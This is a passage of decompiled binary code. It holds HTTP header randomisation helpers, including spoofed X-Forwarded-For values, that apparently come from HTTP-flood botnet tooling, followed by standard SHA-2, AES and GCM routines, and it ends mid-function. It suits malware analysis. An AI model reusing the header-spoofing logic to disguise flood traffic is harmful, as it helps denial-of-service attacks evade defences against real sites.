undefined4 header_get_random_accept(void)

{
  uint uVar1;
  
  uVar1 = rand_next();
  return *(undefined4 *)(PTR_PTR_0008ff24 + (uVar1 % 0x72) * 4 + -0x1868);
}

// ---- header_get_random_accept_encoding @ 00026430 ----
undefined4 header_get_random_accept_encoding(void)

{
  uint uVar1;
  
  uVar1 = rand_next();
  return *(undefined4 *)(PTR_PTR_0008ff24 + (uVar1 % 0x3b) * 4 + -0x1954);
}

// ---- header_get_random_sec_ch_ua @ 00026490 ----
undefined4 header_get_random_sec_ch_ua(void)

{
  uint uVar1;
  
  uVar1 = rand_next();
  return *(undefined4 *)(PTR_PTR_0008ff24 + (uVar1 % 0x85) * 4 + -0x1b68);
}

// ---- header_get_random_cache_control @ 000264f0 ----
undefined4 header_get_random_cache_control(void)

{
  uint uVar1;
  
  uVar1 = rand_next();
  return *(undefined4 *)(PTR_PTR_0008ff24 + (uVar1 % 0x1d) * 4 + -0x1bdc);
}

// ---- header_get_random_x_forwarded_for @ 00026550 ----
undefined4 header_get_random_x_forwarded_for(void)

{
  uint uVar1;
  
  uVar1 = rand_next();
  return *(undefined4 *)(PTR_PTR_0008ff24 + (uVar1 % 0x19) * 4 + -0x1c40);
}

// ---- header_get_random_method @ 000265b0 ----
undefined * header_get_random_method(void)

{
  uint uVar1;
  undefined *puVar2;
  
  uVar1 = rand_next();
  if (uVar1 % 0x32 < 0x2e) {
    puVar2 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2250;
  }
  else if (uVar1 % 0x32 == 0x31) {
    puVar2 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x223c;
  }
  else {
    puVar2 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2244;
  }
  return puVar2;
}

// ---- header_get_random_h2_bundle @ 00026634 ----
void header_get_random_h2_bundle(undefined4 param_1)

{
  uint uVar1;
  
  uVar1 = rand_next();
  (*(code *)PTR_memcpy_0008ffd4)(param_1,PTR_PTR_0008ff24 + (uVar1 % 5) * 0x34 + -0x1d44,0x34);
  return;
}

// ---- sha256_transform @ 000266b8 ----

void sha256_transform(uint *param_1,byte *param_2)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint *puVar4;
  uint uVar5;
  uint uVar6;
  byte *pbVar7;
  byte *pbVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  int *piVar18;
  uint local_120 [64];
  
  puVar4 = local_120;
  pbVar7 = param_2;
  do {
    pbVar8 = pbVar7 + 4;
    *puVar4 = (uint)*pbVar7 << 0x18 | (uint)pbVar7[1] << 0x10 | (uint)pbVar7[3] |
              (uint)pbVar7[2] << 8;
    puVar4 = puVar4 + 1;
    pbVar7 = pbVar8;
  } while (param_2 + 0x40 != pbVar8);
  puVar4 = local_120;
  do {
    uVar5 = puVar4[0xe];
    uVar9 = puVar4[1];
    puVar4[0x10] = ((uVar5 << 0xf | uVar5 >> 0x11) ^ (uVar5 << 0xd | uVar5 >> 0x13) ^ uVar5 >> 10) +
                   puVar4[9] + *puVar4 +
                   ((uVar9 >> 7 | uVar9 << 0x19) ^ (uVar9 << 0xe | uVar9 >> 0x12) ^ uVar9 >> 3);
    puVar4 = puVar4 + 1;
  } while (local_120 + 0x30 != puVar4);
  iVar13 = 0;
  uVar5 = param_1[4];
  uVar9 = *param_1;
  uVar1 = param_1[2];
  uVar10 = param_1[1];
  uVar2 = param_1[6];
  uVar6 = param_1[5];
  uVar16 = param_1[3];
  uVar17 = param_1[7];
  do {
    uVar15 = uVar6;
    uVar14 = uVar2;
    uVar12 = uVar10;
    uVar11 = uVar1;
    uVar10 = uVar9;
    uVar6 = uVar5;
    piVar18 = (int *)((int)local_120 + iVar13);
    iVar3 = iVar13 + -0x7868;
    iVar13 = iVar13 + 4;
    iVar3 = ((uVar6 >> 6 | uVar6 << 0x1a) ^ (uVar6 >> 0xb | uVar6 << 0x15) ^
            (uVar6 << 7 | uVar6 >> 0x19)) + *(int *)(PTR_DAT_0008ffd0 + iVar3) + *piVar18 +
            (~uVar6 & uVar14 ^ uVar6 & uVar15) + uVar17;
    uVar5 = iVar3 + uVar16;
    uVar9 = iVar3 + ((uVar10 >> 2 | uVar10 << 0x1e) ^ (uVar10 >> 0xd | uVar10 << 0x13) ^
                    (uVar10 << 10 | uVar10 >> 0x16)) +
                    ((uVar12 ^ uVar11) & uVar10 ^ uVar12 & uVar11);
    uVar1 = uVar12;
    uVar2 = uVar15;
    uVar16 = uVar11;
    uVar17 = uVar14;
  } while (iVar13 != 0x100);
  *param_1 = *param_1 + uVar9;
  param_1[1] = param_1[1] + uVar10;
  param_1[2] = param_1[2] + uVar12;
  param_1[3] = param_1[3] + uVar11;
  param_1[4] = param_1[4] + uVar5;
  param_1[5] = param_1[5] + uVar6;
  param_1[6] = param_1[6] + uVar15;
  param_1[7] = param_1[7] + uVar14;
  return;
}

// ---- sha256_init @ 00026930 ----

void sha256_init(undefined4 *param_1)

{
  *param_1 = 0x6a09e667;
  param_1[1] = 0xbb67ae85;
  param_1[2] = 0x3c6ef372;
  param_1[3] = 0xa54ff53a;
  param_1[4] = 0x510e527f;
  param_1[5] = 0x9b05688c;
  param_1[6] = 0x1f83d9ab;
  param_1[7] = 0x5be0cd19;
  param_1[0x19] = 0;
  param_1[0x18] = 0;
  param_1[0x1a] = 0;
  return;
}

// ---- sha256_update @ 000269a8 ----

void sha256_update(int param_1,undefined1 *param_2,int param_3)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  undefined1 *puVar4;
  
  puVar4 = param_2 + param_3;
  for (; param_2 != puVar4; param_2 = param_2 + 1) {
    iVar1 = *(int *)(param_1 + 0x68);
    iVar2 = iVar1 + 1;
    *(int *)(param_1 + 0x68) = iVar2;
    *(undefined1 *)(param_1 + iVar1 + 0x20) = *param_2;
    if (iVar2 == 0x40) {
      sha256_transform();
      uVar3 = *(uint *)(param_1 + 100) + 0x200;
      *(uint *)(param_1 + 0x60) =
           (uint)(uVar3 < *(uint *)(param_1 + 100)) + *(int *)(param_1 + 0x60);
      *(uint *)(param_1 + 100) = uVar3;
      *(undefined4 *)(param_1 + 0x68) = 0;
    }
  }
  return;
}

// ---- sha256_final @ 00026a68 ----

void sha256_final(undefined4 *param_1,undefined1 *param_2)

{
  int iVar1;
  undefined1 *puVar2;
  undefined1 *puVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  undefined4 *puVar7;
  DItype DVar8;
  int iVar9;
  undefined4 in_stack_ffffffdc;
  
  uVar5 = param_1[0x1a];
  iVar9 = 0x97e50;
  *(undefined1 *)((int)param_1 + uVar5 + 0x20) = 0x80;
  iVar1 = uVar5 + 1;
  if (0x37 < (int)uVar5) {
    iVar1 = 0;
    if ((int)uVar5 < 0x40) {
      iVar1 = 0x3f - uVar5;
    }
    (*(code *)PTR_memset_0008fea8)((undefined1 *)((int)param_1 + uVar5 + 0x21),0,iVar1);
    sha256_transform(param_1,param_1 + 8);
    iVar1 = 0;
  }
  iVar4 = 0;
  if (iVar1 < 0x39) {
    iVar4 = 0x38 - iVar1;
  }
  (**(code **)(iVar9 + -0x7fa8))((undefined1 *)((int)param_1 + iVar1 + 0x20),0,iVar4);
  uVar6 = uVar5 * 8 + param_1[0x19];
  iVar1 = (uint)(uVar6 < uVar5 * 8) + (uVar5 >> 0x1d | ((int)uVar5 >> 0x1f) << 3) + param_1[0x18];
  param_1[0x18] = iVar1;
  param_1[0x19] = uVar6;
  iVar4 = 0x38;
  puVar7 = param_1 + 0x16;
  do {
    DVar8 = __lshrdi3(CONCAT44(iVar9,in_stack_ffffffdc),iVar1);
    iVar4 = iVar4 + -8;
    *(char *)puVar7 = (char)DVar8;
    puVar7 = (undefined4 *)((int)puVar7 + 1);
  } while (iVar4 != -8);
  sha256_transform(param_1,param_1 + 8);
  puVar2 = param_2;
  do {
    puVar3 = puVar2 + 4;
    *puVar2 = *(undefined1 *)param_1;
    puVar2[1] = (char)*(undefined2 *)param_1;
    puVar2[2] = (char)((uint)*param_1 >> 8);
    puVar2[3] = (char)*param_1;
    param_1 = param_1 + 1;
    puVar2 = puVar3;
  } while (puVar3 != param_2 + 0x20);
  return;
}

// ---- sha512_transform @ 00026c18 ----

void sha512_transform(uint *param_1,byte *param_2)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint *puVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  uint *puVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  byte *pbVar26;
  uint uVar27;
  uint uVar28;
  uint uVar29;
  uint uVar30;
  uint uVar31;
  uint uVar32;
  uint uVar33;
  int iVar34;
  uint uVar35;
  uint uVar36;
  uint uVar37;
  uint uVar38;
  uint uVar39;
  uint local_2f0 [174];
  uint local_38;
  uint local_34;
  
  puVar8 = local_2f0;
  pbVar26 = param_2 + 0x80;
  puVar21 = puVar8;
  do {
    bVar1 = param_2[4];
    bVar2 = param_2[7];
    bVar3 = param_2[5];
    bVar4 = param_2[6];
    *puVar21 = (uint)*param_2 << 0x18 | (uint)param_2[1] << 0x10 | (uint)param_2[2] << 8 |
               (uint)param_2[3];
    param_2 = param_2 + 8;
    puVar21[1] = (uint)bVar2 | (uint)bVar1 << 0x18 | (uint)bVar3 << 0x10 | (uint)bVar4 << 8;
    puVar21 = puVar21 + 2;
  } while (pbVar26 != param_2);
  do {
    uVar27 = puVar8[2];
    uVar19 = puVar8[3];
    uVar17 = puVar8[1] + puVar8[0x13];
    uVar24 = puVar8[0x1c];
    uVar22 = puVar8[0x1d];
    uVar16 = uVar17 + ((uVar27 << 0x1f | uVar19 >> 1) ^ (uVar27 << 0x18 | uVar19 >> 8) ^
                      (uVar27 << 0x19 | uVar19 >> 7));
    uVar20 = uVar16 + ((uVar24 << 0xd | uVar22 >> 0x13) ^ (uVar24 >> 0x1d | uVar22 << 3) ^
                      (uVar24 << 0x1a | uVar22 >> 6));
    puVar8[0x20] = (uint)(uVar20 < uVar16) +
                   (uint)(uVar16 < uVar17) +
                   (uint)(uVar17 < puVar8[1]) + *puVar8 + puVar8[0x12] +
                   ((uVar19 << 0x1f | uVar27 >> 1) ^ (uVar19 << 0x18 | uVar27 >> 8) ^ uVar27 >> 7) +
                   ((uVar22 << 0xd | uVar24 >> 0x13) ^ (uVar22 >> 0x1d | uVar24 << 3) ^ uVar24 >> 6)
    ;
    puVar8[0x21] = uVar20;
    puVar8 = puVar8 + 2;
    iVar34 = 0;
  } while (local_2f0 + 0x80 != puVar8);
  uVar39 = param_1[1];
  uVar38 = param_1[3];
  uVar9 = param_1[5];
  uVar10 = param_1[7];
  uVar11 = param_1[9];
  uVar12 = param_1[0xb];
  uVar13 = param_1[0xd];
  uVar14 = param_1[0xf];
  uVar16 = uVar11;
  uVar17 = uVar39;
  uVar19 = param_1[8];
  uVar20 = *param_1;
  uVar22 = uVar14;
  uVar24 = uVar9;
  uVar27 = uVar38;
  uVar5 = uVar13;
  uVar18 = uVar12;
  uVar6 = param_1[4];
  uVar25 = param_1[2];
  uVar7 = param_1[0xc];
  uVar23 = param_1[10];
  uVar37 = param_1[0xe];
  local_38 = param_1[6];
  local_34 = uVar10;
  do {
    uVar36 = uVar23;
    uVar35 = uVar7;
    uVar33 = uVar25;
    uVar32 = uVar6;
    uVar31 = uVar18;
    uVar30 = uVar5;
    uVar29 = uVar27;
    uVar28 = uVar24;
    uVar25 = uVar20;
    uVar23 = uVar19;
    uVar27 = uVar17;
    uVar18 = uVar16;
    uVar20 = *(uint *)((int)(PTR_DAT_0008ffd0 + iVar34 + -0x7ae8) + 4);
    uVar16 = uVar20 + *(int *)((int)local_2f0 + iVar34 + 4);
    uVar19 = uVar16 + ((uVar23 << 0x12 | uVar18 >> 0xe) ^ (uVar23 << 0xe | uVar18 >> 0x12) ^
                      (uVar23 >> 9 | uVar18 << 0x17));
    uVar17 = uVar19 + (~uVar18 & uVar30 ^ uVar18 & uVar31);
    uVar22 = uVar17 + uVar22;
    iVar15 = (uint)(uVar22 < uVar17) +
             (uint)(uVar17 < uVar19) +
             (uint)(uVar19 < uVar16) +
             (uint)(uVar16 < uVar20) +
             *(int *)(PTR_DAT_0008ffd0 + iVar34 + -0x7ae8) + *(int *)((int)local_2f0 + iVar34) +
             ((uVar18 << 0x12 | uVar23 >> 0xe) ^ (uVar18 << 0xe | uVar23 >> 0x12) ^
             (uVar18 >> 9 | uVar23 << 0x17)) + (~uVar23 & uVar35 ^ uVar23 & uVar36) + uVar37;
    uVar20 = (uVar25 << 4 | uVar27 >> 0x1c) ^ (uVar25 >> 2 | uVar27 << 0x1e) ^
             (uVar25 >> 7 | uVar27 << 0x19);
    uVar19 = uVar20 + ((uVar29 ^ uVar28) & uVar27 ^ uVar29 & uVar28);
    uVar17 = uVar22 + uVar19;
    uVar16 = uVar22 + local_34;
    iVar34 = iVar34 + 8;
    uVar20 = (uint)(uVar17 < uVar22) +
             iVar15 + (uint)(uVar19 < uVar20) +
                      ((uVar27 << 4 | uVar25 >> 0x1c) ^ (uVar27 >> 2 | uVar25 << 0x1e) ^
                      (uVar27 >> 7 | uVar25 << 0x19)) +
                      ((uVar33 ^ uVar32) & uVar25 ^ uVar33 & uVar32);
    uVar19 = (uint)(uVar16 < uVar22) + iVar15 + local_38;
    uVar22 = uVar30;
    uVar24 = uVar29;
    uVar5 = uVar31;
    uVar6 = uVar33;
    uVar7 = uVar36;
    uVar37 = uVar35;
    local_38 = uVar32;
    local_34 = uVar28;
  } while (iVar34 != 0x280);
  param_1[1] = uVar39 + uVar17;
  param_1[4] = (uint)(uVar9 + uVar29 < uVar9) + param_1[4] + uVar33;
  param_1[6] = (uint)(uVar10 + uVar28 < uVar10) + param_1[6] + uVar32;
  param_1[8] = (uint)(uVar11 + uVar16 < uVar11) + param_1[8] + uVar19;
  param_1[10] = (uint)(uVar12 + uVar18 < uVar12) + param_1[10] + uVar23;
  param_1[0xc] = (uint)(uVar13 + uVar31 < uVar13) + param_1[0xc] + uVar36;
  param_1[9] = uVar11 + uVar16;
  *param_1 = (uint)(uVar39 + uVar17 < uVar39) + *param_1 + uVar20;
  param_1[2] = (uint)(uVar38 + uVar27 < uVar38) + param_1[2] + uVar25;
  param_1[3] = uVar38 + uVar27;
  param_1[5] = uVar9 + uVar29;
  param_1[7] = uVar10 + uVar28;
  param_1[0xb] = uVar12 + uVar18;
  param_1[0xd] = uVar13 + uVar31;
  param_1[0xe] = (uint)(uVar14 + uVar30 < uVar14) + param_1[0xe] + uVar35;
  param_1[0xf] = uVar14 + uVar30;
  return;
}

// ---- sha384_init @ 000271b8 ----

void sha384_init(undefined4 *param_1)

{
  param_1[1] = 0xc1059ed8;
  *param_1 = 0xcbbb9d5d;
  param_1[3] = 0x367cd507;
  param_1[2] = 0x629a292a;
  param_1[5] = 0x3070dd17;
  param_1[4] = 0x9159015a;
  param_1[7] = 0xf70e5939;
  param_1[6] = 0x152fecd8;
  param_1[9] = 0xffc00b31;
  param_1[8] = 0x67332667;
  param_1[0xb] = 0x68581511;
  param_1[10] = 0x8eb44a87;
  param_1[0xd] = 0x64f98fa7;
  param_1[0xc] = 0xdb0c2e0d;
  param_1[0xf] = 0xbefa4fa4;
  param_1[0xe] = 0x47b5481d;
  param_1[0x31] = 0;
  param_1[0x30] = 0;
  param_1[0x32] = 0;
  return;
}

// ---- sha384_update @ 00027290 ----

void sha384_update(int param_1,undefined1 *param_2,int param_3)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  undefined1 *puVar4;
  
  puVar4 = param_2 + param_3;
  for (; param_2 != puVar4; param_2 = param_2 + 1) {
    iVar1 = *(int *)(param_1 + 200);
    iVar2 = iVar1 + 1;
    *(int *)(param_1 + 200) = iVar2;
    *(undefined1 *)(param_1 + iVar1 + 0x40) = *param_2;
    if (iVar2 == 0x80) {
      sha512_transform();
      uVar3 = *(uint *)(param_1 + 0xc4) + 0x400;
      *(uint *)(param_1 + 0xc0) =
           (uint)(uVar3 < *(uint *)(param_1 + 0xc4)) + *(int *)(param_1 + 0xc0);
      *(uint *)(param_1 + 0xc4) = uVar3;
      *(undefined4 *)(param_1 + 200) = 0;
    }
  }
  return;
}

// ---- sha384_final @ 00027350 ----

void sha384_final(undefined4 *param_1,undefined1 *param_2)

{
  int iVar1;
  undefined1 *puVar2;
  undefined1 *puVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  DItype DVar7;
  int iVar8;
  undefined4 in_stack_ffffffdc;
  
  uVar5 = param_1[0x32];
  iVar8 = 0x97e50;
  *(undefined1 *)((int)param_1 + uVar5 + 0x40) = 0x80;
  iVar1 = uVar5 + 1;
  if (0x6f < (int)uVar5) {
    iVar1 = 0;
    if ((int)uVar5 < 0x80) {
      iVar1 = 0x7f - uVar5;
    }
    (*(code *)PTR_memset_0008fea8)((undefined1 *)((int)param_1 + uVar5 + 0x41),0,iVar1);
    sha512_transform(param_1,param_1 + 0x10);
    iVar1 = 0;
  }
  iVar4 = 0;
  if (iVar1 < 0x71) {
    iVar4 = 0x70 - iVar1;
  }
  (**(code **)(iVar8 + -0x7fa8))((undefined1 *)((int)param_1 + iVar1 + 0x40),0,iVar4);
  uVar6 = uVar5 * 8 + param_1[0x31];
  iVar1 = (uint)(uVar6 < uVar5 * 8) + (uVar5 >> 0x1d | ((int)uVar5 >> 0x1f) << 3) + param_1[0x30];
  param_1[0x30] = iVar1;
  param_1[0x31] = uVar6;
  param_1[0x2c] = 0;
  param_1[0x2d] = 0;
  iVar4 = 0;
  puVar2 = (undefined1 *)((int)param_1 + 0xbf);
  do {
    DVar7 = __lshrdi3(CONCAT44(iVar8,in_stack_ffffffdc),iVar1);
    iVar4 = iVar4 + 8;
    *puVar2 = (char)DVar7;
    puVar2 = puVar2 + -1;
  } while (iVar4 != 0x40);
  sha512_transform(param_1,param_1 + 0x10);
  puVar2 = param_2;
  do {
    puVar3 = puVar2 + 8;
    *puVar2 = *(undefined1 *)param_1;
    puVar2[1] = (char)*(undefined2 *)param_1;
    puVar2[2] = (char)((uint)*param_1 >> 8);
    puVar2[3] = (char)*param_1;
    puVar2[4] = *(undefined1 *)(param_1 + 1);
    puVar2[5] = (char)*(undefined2 *)(param_1 + 1);
    puVar2[6] = (char)((uint)param_1[1] >> 8);
    puVar2[7] = (char)param_1[1];
    param_1 = param_1 + 2;
    puVar2 = puVar3;
  } while (puVar3 != param_2 + 0x30);
  return;
}

// ---- aes_crypt_block @ 0002753c ----

void aes_crypt_block(undefined4 *param_1,int param_2,int param_3,int param_4)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  undefined2 uVar8;
  uint uVar9;
  byte *pbVar10;
  undefined4 uVar11;
  uint uVar12;
  undefined4 *puVar13;
  int iVar14;
  int iVar15;
  byte *pbVar16;
  byte local_20 [4];
  byte local_1c [4];
  undefined2 local_18;
  undefined2 local_16;
  byte local_14 [4];
  
  uVar12 = 0;
  do {
    uVar9 = uVar12 & 3;
    iVar15 = (int)uVar12 >> 2;
    pbVar16 = (byte *)(param_3 + uVar12);
    uVar12 = uVar12 + 1;
    local_20[iVar15 + uVar9 * 4] = *pbVar16;
  } while (uVar12 != 0x10);
  pbVar16 = local_20;
  puVar13 = param_1;
  do {
    uVar11 = *puVar13;
    *pbVar16 = (byte)((uint)uVar11 >> 0x18) ^ *pbVar16;
    pbVar16[4] = (byte)((uint)uVar11 >> 0x10) ^ pbVar16[4];
    pbVar16[8] = (byte)((uint)uVar11 >> 8) ^ pbVar16[8];
    puVar13 = puVar13 + 1;
    pbVar16[0xc] = (byte)uVar11 ^ pbVar16[0xc];
    pbVar16 = pbVar16 + 1;
  } while (param_1 + 4 != puVar13);
  iVar15 = 1;
  pbVar16 = local_20;
  do {
    do {
      iVar14 = 0;
      pbVar10 = pbVar16;
      do {
        iVar14 = iVar14 + 1;
        *pbVar10 = PTR_DAT_0008ffd0[*pbVar10 - 0x7be8];
        bVar4 = local_14[3];
        bVar3 = local_14[0];
        uVar8 = local_18;
        bVar2 = local_1c[3];
        bVar1 = local_1c[0];
        pbVar10 = pbVar10 + 1;
      } while (iVar14 != 4);
      pbVar16 = pbVar16 + 4;
    } while (&stack0xfffffff0 != pbVar16);
    local_1c[0] = local_1c[1];
    local_1c[1] = local_1c[2];
    local_1c[3] = bVar1;
    local_1c[2] = bVar2;
    local_18 = local_16;
    local_16 = uVar8;
    local_14[3] = local_14[2];
    local_14[2] = local_14[1];
    local_14[0] = bVar4;
    local_14[1] = bVar3;
    pbVar16 = local_20;
    if (iVar15 < param_2) {
      do {
        bVar1 = *pbVar16;
        bVar2 = pbVar16[4];
        bVar3 = pbVar16[8];
        bVar5 = bVar1 ^ bVar2;
        bVar4 = pbVar16[0xc];
        pbVar10 = pbVar16 + 1;
        bVar6 = bVar3 ^ bVar4;
        bVar7 = bVar5 ^ bVar6;
        *pbVar16 = ((char)bVar5 >> 7) * -0x1b ^ bVar1 ^ bVar7 ^ bVar5 << 1;
        pbVar16[4] = ((char)(bVar2 ^ bVar3) >> 7) * -0x1b ^ bVar2 ^ bVar7 ^ (bVar2 ^ bVar3) << 1;
        pbVar16[8] = ((char)bVar6 >> 7) * -0x1b ^ bVar3 ^ bVar7 ^ bVar6 << 1;
        pbVar16[0xc] = ((char)(bVar1 ^ bVar4) >> 7) * -0x1b ^ bVar4 ^ bVar7 ^ (bVar1 ^ bVar4) << 1;
        pbVar16 = pbVar10;
      } while (local_1c != pbVar10);
    }
    puVar13 = param_1 + iVar15 * 4;
    pbVar16 = local_20;
    do {
      uVar11 = *puVar13;
      *pbVar16 = (byte)((uint)uVar11 >> 0x18) ^ *pbVar16;
      pbVar16[4] = (byte)((uint)uVar11 >> 0x10) ^ pbVar16[4];
      pbVar16[8] = (byte)((uint)uVar11 >> 8) ^ pbVar16[8];
      pbVar10 = pbVar16 + 1;
      pbVar16[0xc] = (byte)uVar11 ^ pbVar16[0xc];
      puVar13 = puVar13 + 1;
      pbVar16 = pbVar10;
    } while (local_1c != pbVar10);
    iVar15 = iVar15 + 1;
    pbVar16 = local_20;
  } while (iVar15 <= param_2);
  uVar12 = 0;
  do {
    uVar9 = uVar12 & 3;
    iVar15 = (int)uVar12 >> 2;
    pbVar16 = (byte *)(param_4 + uVar12);
    uVar12 = uVar12 + 1;
    *pbVar16 = local_20[iVar15 + uVar9 * 4];
  } while (uVar12 != 0x10);
  return;
}

// ---- aes_expand_key @ 0002780c ----

void aes_expand_key(byte *param_1,int param_2,uint *param_3)

{
  undefined *puVar1;
  uint uVar2;
  uint *puVar3;
  byte *pbVar4;
  uint uVar5;
  byte *pbVar6;
  
  pbVar6 = param_1 + 0x10;
  puVar3 = param_3;
  if (param_2 != 0x20) {
    do {
      pbVar4 = param_1 + 4;
      *puVar3 = (uint)*param_1 << 0x18 | (uint)param_1[1] << 0x10 | (uint)param_1[3] |
                (uint)param_1[2] << 8;
      puVar1 = PTR_DAT_0008ffd0;
      puVar3 = puVar3 + 1;
      param_1 = pbVar4;
    } while (pbVar6 != pbVar4);
    uVar5 = 4;
    do {
      uVar2 = param_3[3];
      if ((uVar5 & 3) == 0) {
        uVar2 = (uint)(byte)puVar1[((int)uVar5 >> 2) + -0x7bf5] << 0x18 ^
                ((uint)(byte)puVar1[(uVar2 & 0xff) - 0x7be8] << 8 |
                (uint)(byte)puVar1[((uVar2 << 8) >> 0x18) - 0x7be8] << 0x18 |
                (uint)(byte)puVar1[(uVar2 >> 0x18) - 0x7be8] |
                (uint)(byte)puVar1[((uVar2 << 8) >> 0x10 & 0xff) - 0x7be8] << 0x10);
      }
      uVar5 = uVar5 + 1;
      param_3[4] = *param_3 ^ uVar2;
      param_3 = param_3 + 1;
    } while (uVar5 != 0x2c);
    return;
  }
  pbVar6 = param_1;
  do {
    pbVar4 = pbVar6 + 4;
    *puVar3 = (uint)*pbVar6 << 0x18 | (uint)pbVar6[1] << 0x10 | (uint)pbVar6[3] |
              (uint)pbVar6[2] << 8;
    puVar1 = PTR_DAT_0008ffd0;
    puVar3 = puVar3 + 1;
    pbVar6 = pbVar4;
  } while (param_1 + 0x20 != pbVar4);
  uVar5 = 8;
  do {
    uVar2 = param_3[7];
    if ((uVar5 & 7) == 0) {
      uVar2 = (uint)(byte)puVar1[((int)uVar5 >> 3) + -0x7bf5] << 0x18 ^
              ((uint)(byte)puVar1[(uVar2 & 0xff) - 0x7be8] << 8 |
              (uint)(byte)puVar1[((uVar2 << 8) >> 0x18) - 0x7be8] << 0x18 |
              (uint)(byte)puVar1[(uVar2 >> 0x18) - 0x7be8] |
              (uint)(byte)puVar1[((uVar2 << 8) >> 0x10 & 0xff) - 0x7be8] << 0x10);
    }
    else if ((uVar5 & 7) == 4) {
      uVar2 = (uint)(byte)puVar1[(uVar2 >> 8 & 0xff) - 0x7be8] << 8 |
              (uint)(byte)puVar1[(uVar2 >> 0x18) - 0x7be8] << 0x18 |
              (uint)(byte)puVar1[(uVar2 & 0xff) - 0x7be8] |
              (uint)(byte)puVar1[(uVar2 >> 0x10 & 0xff) - 0x7be8] << 0x10;
    }
    uVar5 = uVar5 + 1;
    param_3[8] = *param_3 ^ uVar2;
    param_3 = param_3 + 1;
  } while (uVar5 != 0x3c);
  return;
}

// ---- aes_crypt @ 00027a70 ----

void aes_crypt(undefined4 param_1,int param_2)

{
  undefined4 uVar1;
  
  if (param_2 == 0x20) {
    uVar1 = 0xe;
  }
  else {
    uVar1 = 10;
  }
  aes_crypt_block(param_1,uVar1);
  return;
}

// ---- ghash_mult @ 00027aa0 ----

void ghash_mult(int param_1,undefined4 param_2)

{
  byte bVar1;
  byte *pbVar2;
  int iVar3;
  uint uVar4;
  byte *pbVar5;
  byte *pbVar6;
  byte local_28 [14];
  byte local_1a [2];
  undefined4 local_18;
  undefined4 local_14;
  undefined4 local_10;
  undefined4 local_c;
  
  local_18 = 0;
  local_14 = 0;
  local_10 = 0;
  local_c = 0;
  pbVar2 = (byte *)(*(code *)PTR_memcpy_0008ffd4)(local_28,param_2,0x10);
  uVar4 = 0;
  do {
    pbVar5 = (byte *)&local_18;
    if (((int)(uint)*(byte *)(param_1 + ((int)uVar4 >> 3)) >> (~uVar4 & 7) & 1U) != 0) {
      iVar3 = 0;
      do {
        pbVar6 = pbVar2 + iVar3;
        iVar3 = iVar3 + 1;
        *pbVar5 = *pbVar6 ^ *pbVar5;
        pbVar5 = pbVar5 + 1;
      } while (iVar3 != 0x10);
    }
    pbVar5 = local_1a + 1;
    bVar1 = local_1a[1] & 1;
    do {
      *pbVar5 = *pbVar5 >> 1 | pbVar5[-1] << 7;
      pbVar5 = pbVar5 + -1;
    } while (pbVar2 != pbVar5);
    local_28[0] = local_28[0] >> 1;
    if (bVar1 != 0) {
      local_28[0] = local_28[0] ^ 0xe1;
    }
    uVar4 = uVar4 + 1;
  } while (uVar4 != 0x80);
  (*(code *)PTR_memcpy_0008ffd4)(param_1,&local_18,0x10);
  return;
}

// ---- gcm_ghash @ 00027bb4 ----

void gcm_ghash(undefined4 param_1,int param_2,uint param_3,int param_4,uint param_5,
              undefined4 param_6)

{
  undefined4 *puVar1;
  uint uVar2;
  uint uVar3;
  byte *pbVar4;
  byte *pbVar5;
  uint uVar6;
  int iVar7;
  undefined4 *puVar8;
  DItype DVar9;
  int iVar10;
  undefined4 in_stack_ffffffac;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  byte local_40 [16];
  uint local_30;
  undefined4 *local_2c;
  
  iVar10 = 0x97e50;
  local_40[0] = 0;
  local_40[1] = 0;
  local_40[2] = 0;
  local_40[3] = 0;
  local_40[4] = 0;
  local_40[5] = 0;
  local_40[6] = 0;
  local_40[7] = 0;
  local_40[8] = 0;
  local_40[9] = 0;
  local_40[10] = 0;
  local_40[0xb] = 0;
  local_40[0xc] = 0;
  local_40[0xd] = 0;
  local_40[0xe] = 0;
  local_40[0xf] = 0;
  uVar2 = 0;
  pbVar4 = local_40;
  do {
    pbVar5 = (byte *)(param_2 + uVar2);
    uVar2 = uVar2 + 1;
    *pbVar4 = *pbVar5 ^ *pbVar4;
    pbVar4 = pbVar4 + 1;
  } while (param_3 != uVar2);
  ghash_mult(local_40,param_1);
  for (uVar2 = 0; uVar6 = param_5 - uVar2, uVar2 < param_5; uVar2 = uVar2 + 0x10) {
    if (0x10 < uVar6) {
      uVar6 = 0x10;
    }
    uVar3 = 0;
    pbVar4 = local_40;
    do {
      pbVar5 = (byte *)(param_4 + uVar2 + uVar3);
      uVar3 = uVar3 + 1;
      *pbVar4 = *pbVar5 ^ *pbVar4;
      pbVar4 = pbVar4 + 1;
    } while (uVar6 != uVar3);
    ghash_mult(local_40,param_1);
  }
  local_2c = &local_50;
  local_30 = param_3 >> 0x1d;
  local_50 = 0;
  local_4c = 0;
  local_48 = 0;
  local_44 = 0;
  iVar7 = 0;
  puVar8 = local_2c;
  do {
    DVar9 = __lshrdi3(CONCAT44(iVar10,in_stack_ffffffac),local_30);
    *(char *)((int)puVar8 + 7) = (char)DVar9;
    DVar9 = __lshrdi3(CONCAT44(iVar10,in_stack_ffffffac),param_5 >> 0x1d);
    puVar1 = local_2c;
    iVar7 = iVar7 + 8;
    *(char *)((int)puVar8 + 0xf) = (char)DVar9;
    puVar8 = (undefined4 *)((int)puVar8 + -1);
  } while (iVar7 != 0x40);
  iVar7 = 0;
  pbVar4 = local_40;
  do {
